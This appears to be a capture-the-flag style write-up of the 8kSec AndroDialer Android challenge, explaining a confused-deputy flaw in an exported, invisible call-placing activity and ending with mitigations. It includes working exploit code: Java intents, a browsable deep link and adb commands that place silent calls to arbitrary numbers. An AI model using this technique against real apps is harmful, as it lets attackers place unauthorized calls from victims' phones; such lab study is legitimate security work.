---
title: "AndroDialer - 8kSec (The Ultimate Phone Experience)"
published: 2026-08-02
description: "A full walkthrough of the 8kSec AndroDialer challenge: a confused-deputy flaw where an exported, permission-less Activity lets any app place silent calls to arbitrary numbers, borrowing the dialer's own CALL_PHONE permission - no root, no runtime grant."
image: "/img/certs/8ksec/androdialer.jpg"
tags: [android, 8ksec, mobile-hacking-lab, confused-deputy, exported-components, deep-link, intent, reverse-engineering]
category: "mobile"
draft: false
---

## The challenge

AndroDialer is sold as *The Ultimate Phone Experience* - a dialer. The target package is `com.eightksec.androdialer`, and the task 8kSec sets is to build a **malicious application that places unauthorized phone calls to arbitrary numbers without the victim's knowledge or consent**, on a non-rooted device up to Android 15, and - this is the sharp part - **without our app requesting a single runtime permission**.

That last constraint is what makes it interesting. Placing a call normally needs `CALL_PHONE`, a dangerous permission the user has to approve. The whole point of the challenge is to make the call *without* asking for it, which means the capability has to come from somewhere else.

Tools: **jadx-gui** for the static review, **Android Studio** to build the attacker app, and **adb** to install and test.

## First look

Install it and use it like a normal dialer first:

```bash
adb install -r AndroDialer.apk
```

It behaves like a phone app - which tells us it must hold `CALL_PHONE` itself. That is the permission we are going to borrow.

## Reading the manifest in jadx-gui

Open the APK in **jadx-gui** and go straight to *Resources → AndroidManifest.xml*. Two things line up.

First, the app declares the dangerous permission we expected:

```xml
<uses-permission android:name="android.permission.CALL_PHONE"/>
```

On its own that is perfectly normal for a dialer. The problem is the component next to it - an **exported** activity with **no permission guard** that is clearly built to place calls:

```xml
<activity
    android:name="com.eightksec.androdialer.CallHandlerServiceActivity"
    android:exported="true"
    android:theme="@android:style/Theme.NoDisplay"
    android:excludeFromRecents="true"
    android:taskAffinity="">
  <intent-filter>
    <action android:name="com.eightksec.androdialer.action.PERFORM_CALL"/>
    <category android:name="android.intent.category.DEFAULT"/>
  </intent-filter>
  <intent-filter>
    <action android:name="android.intent.action.VIEW"/>
    <category android:name="android.intent.category.DEFAULT"/>
    <category android:name="android.intent.category.BROWSABLE"/>
    <data android:scheme="tel"/>
  </intent-filter>
  <intent-filter>
    <action android:name="android.intent.action.VIEW"/>
    <category android:name="android.intent.category.DEFAULT"/>
    <category android:name="android.intent.category.BROWSABLE"/>
    <data android:scheme="dialersec" android:host="call"/>
  </intent-filter>
</activity>
```

Every attribute here is a small red flag, and together they are loud:

- **`android:exported="true"`** - any app on the device can start this activity directly.
- **No `android:permission`** - nothing gates who is allowed to.
- **`Theme.NoDisplay` + `excludeFromRecents`** - the activity is invisible and leaves no trace in Recents, so whatever it does happens silently.
- **`PERFORM_CALL`** custom action - the name tells you exactly what it is for.
- A **`dialersec://call`** deep link - a second, browsable way in.

## Inside CallHandlerServiceActivity

Following the activity in jadx-gui, it reads the destination number out of the incoming intent (from the extra, or the `tel:` / `dialersec://call` data) and then places the call using the app's own permission:

```java
// simplified from the decompiled CallHandlerServiceActivity
String number = getIntent().getStringExtra("phone_number");
if (number == null && getIntent().getData() != null) {
    number = getIntent().getData().getSchemeSpecificPart();   // tel:/dialersec
}
Intent call = new Intent(Intent.ACTION_CALL, Uri.parse("tel:" + number));
startActivity(call);   // AndroDialer holds CALL_PHONE, so this just works
finish();
```

There is no check on *who* sent the intent, and no confirmation shown to the user. The activity simply trusts the caller and dials.

## The vulnerability - a confused deputy

This is the classic **confused-deputy** pattern. AndroDialer is the deputy: it legitimately holds `CALL_PHONE`. Because `CallHandlerServiceActivity` is exported and unprotected, any other app can ask the deputy to act on its behalf, and the deputy uses *its* permission to carry out *our* request. Our malicious app never needs `CALL_PHONE` - it borrows AndroDialer's.

## Building the attacker app

In **Android Studio** we create an app that requests **no permissions at all**. All it does is fire the exported activity with a number we choose - either through the custom action or the deep link:

```java
// Option A - the custom PERFORM_CALL action, addressed to the component
Intent i = new Intent("com.eightksec.androdialer.action.PERFORM_CALL");
i.setClassName("com.eightksec.androdialer",
               "com.eightksec.androdialer.CallHandlerServiceActivity");
i.putExtra("phone_number", "+1234567890");
startActivity(i);

// Option B - the browsable deep link (also reachable from a web page)
startActivity(new Intent(Intent.ACTION_VIEW,
        Uri.parse("dialersec://call?number=+1234567890")));
```

## Running it

Install both apps and trigger ours:

```bash
adb install -r AndroDialer.apk
adb install -r attacker.apk
# then launch the attacker app's button, or:
adb shell am start -a android.intent.action.VIEW -d "dialersec://call?number=+1234567890"
```

Because `CallHandlerServiceActivity` is `Theme.NoDisplay` and excluded from Recents, the call is placed with no visible UI and nothing in the task list - the victim never sees it happen. We have made a call to an arbitrary number without ever holding `CALL_PHONE`.

## Mitigations

- **Do not export a component that performs a privileged action.** Set `android:exported="false"`, or guard `CallHandlerServiceActivity` with a `signature`-level `android:permission` so only trusted callers can reach it.
- **Verify the caller** before acting on a cross-app intent, and never dial a number that arrived from an untrusted source without the user confirming it.
- **Do not let an invisible activity place calls.** A dial action should be visible and user-initiated, so a borrowed permission can't be used silently.
